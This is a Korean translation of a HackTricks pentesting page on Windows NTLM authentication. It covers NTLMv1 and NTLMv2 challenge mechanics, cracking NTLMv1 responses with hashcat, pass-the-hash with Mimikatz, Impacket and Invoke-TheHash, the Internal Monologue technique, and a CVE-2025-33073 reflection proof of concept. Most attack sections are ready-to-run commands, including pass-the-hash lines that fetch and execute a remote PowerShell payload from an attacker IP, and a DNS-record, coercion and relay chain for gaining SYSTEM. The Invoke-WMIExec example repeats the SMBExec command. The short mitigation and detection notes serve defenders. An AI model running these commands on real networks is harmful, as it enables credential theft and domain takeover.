# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

**Windows XP와 Server 2003**이 운영되는 환경에서는 LM(Lan Manager) 해시가 사용되지만, 이러한 해시는 쉽게 손상될 수 있다는 점이 널리 알려져 있습니다. 특정 LM 해시인 `AAD3B435B51404EEAAD3B435B51404EE`는 LM을 사용하지 않는 경우를 나타내며, 빈 문자열의 해시입니다.

기본적으로 **Kerberos** 인증 프로토콜이 주요 인증 방법으로 사용됩니다. 특정 상황에서는 NTLM(NT LAN Manager)이 사용됩니다. Active Directory가 없거나, 도메인이 존재하지 않거나, 잘못된 구성으로 Kerberos가 작동하지 않거나, 유효한 호스트 이름 대신 IP 주소를 사용해 연결을 시도하는 경우입니다.

네트워크 패킷에 **"NTLMSSP"** 헤더가 있으면 NTLM 인증 프로세스가 진행 중임을 나타냅니다.

LM, NTLMv1 및 NTLMv2 인증 프로토콜은 `%windir%\Windows\System32\msv1\_0.dll`에 있는 특정 DLL을 통해 지원됩니다.

**핵심 사항**:

- LM 해시는 취약하며, 빈 LM 해시(`AAD3B435B51404EEAAD3B435B51404EE`)는 LM을 사용하지 않음을 나타냅니다.
- Kerberos가 기본 인증 방법이며, 특정 조건에서만 NTLM을 사용합니다.
- NTLM 인증 패킷은 "NTLMSSP" 헤더로 식별할 수 있습니다.
- LM, NTLMv1 및 NTLMv2 프로토콜은 시스템 파일 `msv1\_0.dll`에서 지원됩니다.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 및 NTLMv2

사용할 프로토콜을 확인하고 구성할 수 있습니다.

### GUI

_secpol.msc_ 를 실행한 다음 로컬 정책 -> 보안 옵션 -> 네트워크 보안: LAN Manager 인증 수준으로 이동합니다. 수준은 0부터 5까지 총 6가지입니다.

![LM, NTLMv1 및 NTLMv2 - GUI: secpol.msc 실행 - 로컬 정책 - 보안 옵션 - 네트워크 보안: LAN Manager 인증 수준. 수준은 0부터 5까지 총 6가지](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>레지스트리

이렇게 하면 수준이 5로 설정됩니다.

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

가능한 값:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>기본 NTLM 도메인 인증 체계

1. **사용자**가 자신의 **자격 증명**을 입력합니다.
2. 클라이언트 컴퓨터가 **도메인 이름**과 **사용자 이름**을 전송하여 **인증 요청을 보냅니다**.
3. **서버**가 **챌린지**를 보냅니다.
4. **클라이언트는** 비밀번호 해시를 키로 사용해 **챌린지**를 암호화한 뒤 응답으로 보냅니다.
5. **서버는** **도메인 컨트롤러**에 **도메인 이름, 사용자 이름, 챌린지, 응답**을 보냅니다. Active Directory가 구성되어 있지 **않거나** 도메인 이름이 서버 이름인 경우, 자격 증명은 **로컬에서 확인**됩니다.
6. **도메인 컨트롤러는 모든 것이 올바른지 확인**한 뒤 서버에 정보를 보냅니다.

**서버**와 **도메인 컨트롤러**는 **보안 채널**을 **Netlogon** 서버를 통해 만들 수 있습니다. 도메인 컨트롤러는 서버의 비밀번호를 알고 있기 때문입니다(비밀번호는 **NTDS.DIT** 데이터베이스에 있습니다).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>로컬 NTLM 인증 방식

인증 방식은 **앞서 언급한 것과 같지만** , **서버**는 **SAM** 파일에서 인증을 시도하는 사용자의 **해시**를 알고 있습니다. 따라서 도메인 컨트롤러에 묻는 대신 **서버가 직접 확인**하여 사용자가 인증할 수 있는지 판단합니다.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>NTLMv1 챌린지

**챌린지 길이는 8바이트**이고 **응답 길이는 24바이트**입니다.

**NT 해시(16바이트)** 를 각각 **7바이트씩 3개 부분**으로 나눕니다(7B + 7B + (2B+0x00\*5)). **마지막 부분은 0으로 채워집니다**. 그런 다음 **챌린지**를 각 부분과 **개별적으로 암호화**하고, 암호화된 **결과** 바이트를 **연결**합니다. 총 길이: 8B + 8B + 8B = 24바이트입니다.

**문제점**:

- **무작위성** 부족
- NT 해시를 알아내기 위해 세 부분을 **각각 공격할 수 있습니다** .
- **DES는 해독할 수 있습니다**.
- 세 번째 키는 항상 **0 다섯 개**로 구성됩니다.
- **같은 챌린지**가 주어지면 **응답**도 **같습니다**. 따라서 피해자에게 "**챌린지** "로 문자열 "**1122334455667788**"을 보내고, **미리 계산된 레인보우 테이블**을 사용해 응답을 공격할 수 있습니다.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1 공격

제약 없는 위임은 최신 환경에서 덜 흔하지만, 접근 가능한 **Print Spooler 서비스**를 악용해 해당 호스트에 인증을 강제로 요청할 수 있습니다.

이미 AD에서 보유한 자격 증명/세션을 악용해 **프린터가 인증을 수행하도록 요청**하고, 사용자가 제어하는 **호스트**에 인증하게 할 수 있습니다. 그런 다음 `metasploit auxiliary/server/capture/smb` 또는 `responder`를 사용해 **인증 챌린지를 1122334455667788로 설정**하고 인증 시도를 캡처할 수 있습니다. **NTLMv1**을 사용한 인증이라면 이를 **크랙할** 수 있습니다.\
`responder`를 사용 중이라면 **`--lm` 플래그를 사용해** **인증**을 **하위 버전으로 낮춰** 볼 수 있습니다.\
_이 기법을 사용하려면 NTLMv1을 통해 인증해야 합니다(NTLMv2는 유효하지 않습니다)._

프린터는 인증 과정에서 컴퓨터 계정을 사용하며, 컴퓨터 계정에는 **길고 무작위적인 비밀번호**가 설정되어 있어 일반적인 **사전**을 사용해서는 **아마 알아내기 어려울 것**이라는 점을 기억하세요. 하지만 **NTLMv1** 인증은 **DES를 사용하므로** ([자세한 정보](#ntlmv1-challenge)) DES 크래킹 전용 서비스를 사용하면 비밀번호를 알아낼 수 있습니다(예를 들어 [https://crack.sh/](https://crack.sh) 또는 [https://ntlmv1.com/](https://ntlmv1.com)을 사용할 수 있습니다).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Hashcat을 이용한 NTLMv1 공격

[NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi)을 사용해 NTLMv1을 공격할 수도 있습니다. 이 도구는 캡처한 NTLMv1 메시지를 Hashcat에 적합한 형식으로 변환합니다.<sup>[[1]](#references)</sup>

명령어

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

다음과 같은 결과가 출력됩니다.

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

다음 내용을 담은 파일을 만듭니다.

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Hashcat을 실행합니다(배포 실행은 hashtopolis와 같은 도구를 사용하는 것이 가장 좋습니다). 그렇지 않으면 며칠이 걸립니다.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

이 경우 비밀번호가 password라는 것을 알고 있으므로 데모를 위해 편법을 사용하겠습니다.

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

이제 hashcat-utilities를 사용해 크랙된 DES 키를 NTLM 해시의 일부로 변환해야 합니다.

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

마지막 부분도 마무리합니다.

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

이들을 함께 결합합니다.

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>NTLMv2 챌린지

**챌린지 길이는 8바이트**이며 **응답 두 개가 전송됩니다**. 하나는 길이가 **24바이트**이고 **다른 하나**의 길이는 **가변적**입니다.

**첫 번째 응답**은 **클라이언트와 도메인**으로 구성된 **문자열**을 **HMAC_MD5**로 암호화해 생성하며, **키**로는 **NT 해시**의 **MD4 해시**를 사용합니다. 그런 다음 **결과**를 **키**로 사용하여 **챌린지**를 **HMAC_MD5**로 암호화합니다. 여기에 **8바이트 클라이언트 챌린지를 추가합니다**. 총 24바이트입니다.

**두 번째 응답**은 **여러 값** (새 클라이언트 챌린지, **타임스탬프** 등)을 사용해 생성하여 **재전송 공격**을 방지합니다.

**성공적인 인증 교환이 포함된 PCAP**이 있다면 도메인, 사용자 이름, 서버 챌린지 및 NTLMv2 응답을 추출하고 캡처 데이터를 Hashcat 형식으로 변환한 다음, 비밀번호 복구를 시도할 때 모드 `5600`을 사용하세요. 보관된 실습 안내서에는 패킷 필드 추출 절차가 있으며, Hashcat의 예제에서는 현재 허용되는 형식을 설명합니다.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>패스 더 해시

**피해자의 해시를 확보하면**, 이를 사용해 해당 사용자를 **가장**할 수 있습니다.\
해당 **해시**를 사용해 **NTLM 인증을 수행**할 **도구**를 **사용**해야 합니다. **또는** 새 **sessionlogon**을 만들고 해당 **해시**를 **LSASS** 내부에 **주입**할 수도 있습니다. 그러면 **NTLM 인증이 수행될 때마다** 해당 **해시가 사용됩니다.** 마지막 방법은 mimikatz가 사용하는 방식입니다.

**컴퓨터 계정을 사용해서도 패스 더 해시 공격을 수행할 수 있다는 점을 기억하세요.**

### **Mimikatz**

**관리자 권한으로 실행해야 합니다**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

이 명령은 현재 로컬 사용자로 프로세스를 실행하고, LSASS는 제공된 자격 증명을 해당 프로세스의 아웃바운드 네트워크 로그온에 연결합니다. 그런 다음 일반 텍스트 암호를 몰라도 `runas /netonly`와 마찬가지로 제공된 사용자로 네트워크 리소스에 액세스할 수 있습니다.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Linux에서 패스 더 해시

Linux에서 패스 더 해시를 사용해 Windows 시스템에서 코드를 실행할 수 있습니다.\
[**Impacket PsExec을 사용한 실전 패스 더 해시 실행 예제를 확인하세요.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Impacket Windows 컴파일 도구

여기에서[ Windows용 Impacket 바이너리를 다운로드](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries)할 수 있습니다.

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (이 경우 명령을 지정해야 합니다. cmd.exe와 powershell.exe는 대화형 셸을 얻는 데 사용할 수 없습니다.)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- 그 밖에도 Impacket 바이너리가 여러 개 있습니다...

### Invoke-TheHash

여기에서 PowerShell 스크립트를 가져올 수 있습니다: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

이 함수는 앞서 설명한 모드를 결합합니다. **여러 호스트**를 전달하고, 선택한 대상을 제외하며, _SMBExec, WMIExec, SMBClient,_ 또는 _SMBEnum_ 을 선택할 수 있습니다. **SMBExec** 또는 **WMIExec**를 _**Command**_ 매개변수 없이 선택하면 충분한 권한이 있는지 여부만 확인합니다.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM 패스 더 해시](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows 자격 증명 편집기(WCE)

**관리자 권한으로 실행해야 합니다**

이 도구는 mimikatz와 동일한 작업을 수행합니다(LSASS 메모리 수정).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>사용자 이름과 비밀번호를 사용한 수동 Windows 원격 실행


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Windows 호스트에서 자격 증명 추출

자세한 내용은 [**Windows 자격 증명 탈취**](../stealing-credentials/README.md)를 참조하세요.

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Internal Monologue 공격

Internal Monologue 공격은 공격자가 **LSASS 프로세스와 직접 상호작용하지 않고도** 피해자 컴퓨터에서 NTLM 해시를 가져올 수 있는 은밀한 자격 증명 추출 기법입니다. 메모리에서 직접 해시를 읽으며 엔드포인트 보안 솔루션이나 Credential Guard에 자주 차단되는 Mimikatz와 달리, 이 공격은 **Security Support Provider Interface(SSPI)를 통한 NTLM 인증 패키지(MSV1_0)의 로컬 호출**을 활용합니다. 먼저 공격자는 NetNTLMv1을 허용하도록 **NTLM 설정을 다운그레이드**합니다(예: LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic). 그런 다음 실행 중인 프로세스에서 얻은 기존 사용자 토큰을 가장하고 로컬에서 NTLM 인증을 트리거하여 알려진 챌린지를 사용한 NetNTLMv1 응답을 생성합니다.<sup>[[4]](#references)</sup>

이러한 NetNTLMv1 응답을 캡처한 후 공격자는 **미리 계산된 레인보우 테이블**을 사용해 원래 NTLM 해시를 빠르게 복구할 수 있으므로, 측면 이동을 위한 Pass-the-Hash 공격을 추가로 수행할 수 있습니다. 중요한 점은 Internal Monologue 공격은 네트워크 트래픽을 생성하거나 코드를 주입하거나 메모리를 직접 덤프하지 않아 은밀하게 수행된다는 것입니다. 따라서 Mimikatz와 같은 기존 기법보다 방어자가 탐지하기 어렵습니다.

보안 정책 시행으로 인해 NetNTLMv1이 허용되지 않으면 공격자는 NetNTLMv1 응답을 가져오지 못할 수 있습니다.

이 경우에 대응하기 위해 Internal Monologue 도구가 업데이트되었습니다. 도구는 `AcceptSecurityContext()`를 사용해 서버 토큰을 동적으로 획득하여 NetNTLMv1이 실패하더라도 **NetNTLMv2 응답을 캡처**합니다. NetNTLMv2는 크래킹하기 훨씬 어렵지만, 제한적인 경우 릴레이 공격이나 오프라인 무차별 대입 공격의 경로가 될 수 있습니다.

PoC는 **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)** 에서 확인할 수 있습니다.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM 릴레이와 Responder

**해당 공격을 수행하는 방법에 관한 자세한 가이드는 여기에서 확인하세요:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>네트워크 캡처에서 NTLM 챌린지 파싱

**다음 항목을 사용할 수 있습니다** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>직렬화된 SPN을 통한 NTLM 및 Kerberos *리플렉션* (CVE-2025-33073)

Windows에는 호스트에서 시작된 NTLM(또는 Kerberos) 인증이 **동일한** 호스트로 다시 릴레이되어 SYSTEM 권한을 획득하는 *리플렉션* 공격을 방지하기 위한 여러 완화 기능이 포함되어 있습니다.  

Microsoft는 MS08-068(SMB→SMB), MS09-013(HTTP→SMB), MS15-076(DCOM→DCOM) 및 이후 패치로 대부분의 공개 체인을 차단했지만, **CVE-2025-33073**은 *마샬링된* (직렬화된) 대상 정보가 포함된 **서비스 사용자 이름(SPN)을 SMB 클라이언트가 잘라내는 방식**을 악용하면 보호 기능을 여전히 우회할 수 있음을 보여 줍니다.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>버그 요약
1. 공격자는 마샬링된 SPN을 라벨에 인코딩한 **DNS A 레코드**를 등록합니다. 예:
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. 피해자가 해당 호스트 이름으로 인증하도록 유도합니다(PetitPotam, DFSCoerce 등).
3. SMB 클라이언트가 대상 문자열 `cifs/srv11UWhRCAAAAA…`을 `lsasrv!LsapCheckMarshalledTargetInfo`에 전달하면, `CredUnmarshalTargetInfo` 호출은 직렬화된 블롭을 **제거하여** **`cifs/srv1`** 만 남깁니다.
4. 이제 `msv1_0!SspIsTargetLocalhost`(또는 이에 해당하는 Kerberos 기능)은 짧은 호스트 부분이 컴퓨터 이름(`SRV1`)과 일치하므로 대상을 *localhost*로 간주합니다.
5. 그 결과, 서버는 `NTLMSSP_NEGOTIATE_LOCAL_CALL`을 설정하고 **LSASS의 SYSTEM 액세스 토큰**을 컨텍스트에 주입합니다(Kerberos에서는 SYSTEM으로 표시된 서브세션 키가 생성됩니다).
6. 해당 인증을 `ntlmrelayx.py` **또는** `krbrelayx.py`로 릴레이하면 동일한 호스트에서 전체 SYSTEM 권한을 얻습니다.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>간단한 PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>패치 및 완화 조치
* **CVE-2025-33073**용 KB 패치는 `mrxsmb.sys::SmbCeCreateSrvCall`에 검사를 추가하여 마샬링된 정보가 포함된 대상에 대한 SMB 연결을 차단합니다(`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* SMB 릴레이 대상에 **SMB 서명**을 적용하세요. 다른 대상의 경우 해당 프로토콜 자체의 서명 또는 확장 보호 요구 사항과 패치 수준을 평가하세요. SMB 서명만으로 HTTPS WinRM 릴레이가 가능한지는 판단할 수 없습니다.
* `*<base64>...*`와 유사한 DNS 레코드를 모니터링하고 인증 유도 벡터(PetitPotam, DFSCoerce, AuthIP 등)를 차단하세요.

### <span class="translation-source-anchor" id="detection-ideas"></span>탐지 아이디어
* 클라이언트 IP ≠ 서버 IP인 경우 `NTLMSSP_NEGOTIATE_LOCAL_CALL`이 포함된 네트워크 캡처.
* 서브세션 키와 호스트 이름과 동일한 클라이언트 주체가 포함된 Kerberos AP-REQ.
* Windows 이벤트 4624/4648에서 SYSTEM 로그온 직후 동일한 호스트에서 원격 SMB 쓰기가 발생하는 경우.<sup>[[5]](#references)</sup>

직렬화된 대상 정보 DNS 이름은 유도된 인증을 공격자에게 보내 AD CS 웹 등록 엔드포인트로 **교차 프로토콜 릴레이**하는 데에도 사용할 수 있습니다. 이는 동일 호스트 반사와는 별개의 결과입니다. [ESC8 등록 조건](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), DNS 쓰기 권한, 인증 유도 경로 및 대상의 패치 수준을 각각 독립적으로 평가해야 합니다.

**2026년 3월** 로컬 반사 변형이 **SMB 임의 포트**와 **TCP 연결 재사용**을 악용해 `NT AUTHORITY\SYSTEM`에 도달하는 경우에 대해서는 다음을 참조하세요:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료
- [1] [evilmog/ntlmv1-multi – NTLMv1 멀티툴](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcat 예제 해시 – NetNTLMv2(모드 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell 패스 더 해시 유틸리티](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [내부 모놀로그 공격: LSASS를 건드리지 않고 NTLM 해시 가져오기](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM 리플렉션은 죽었다, NTLM 리플렉션이여 영원하라!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [NTLMv2 해시 크래킹 – 801Labs(인터넷 아카이브)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
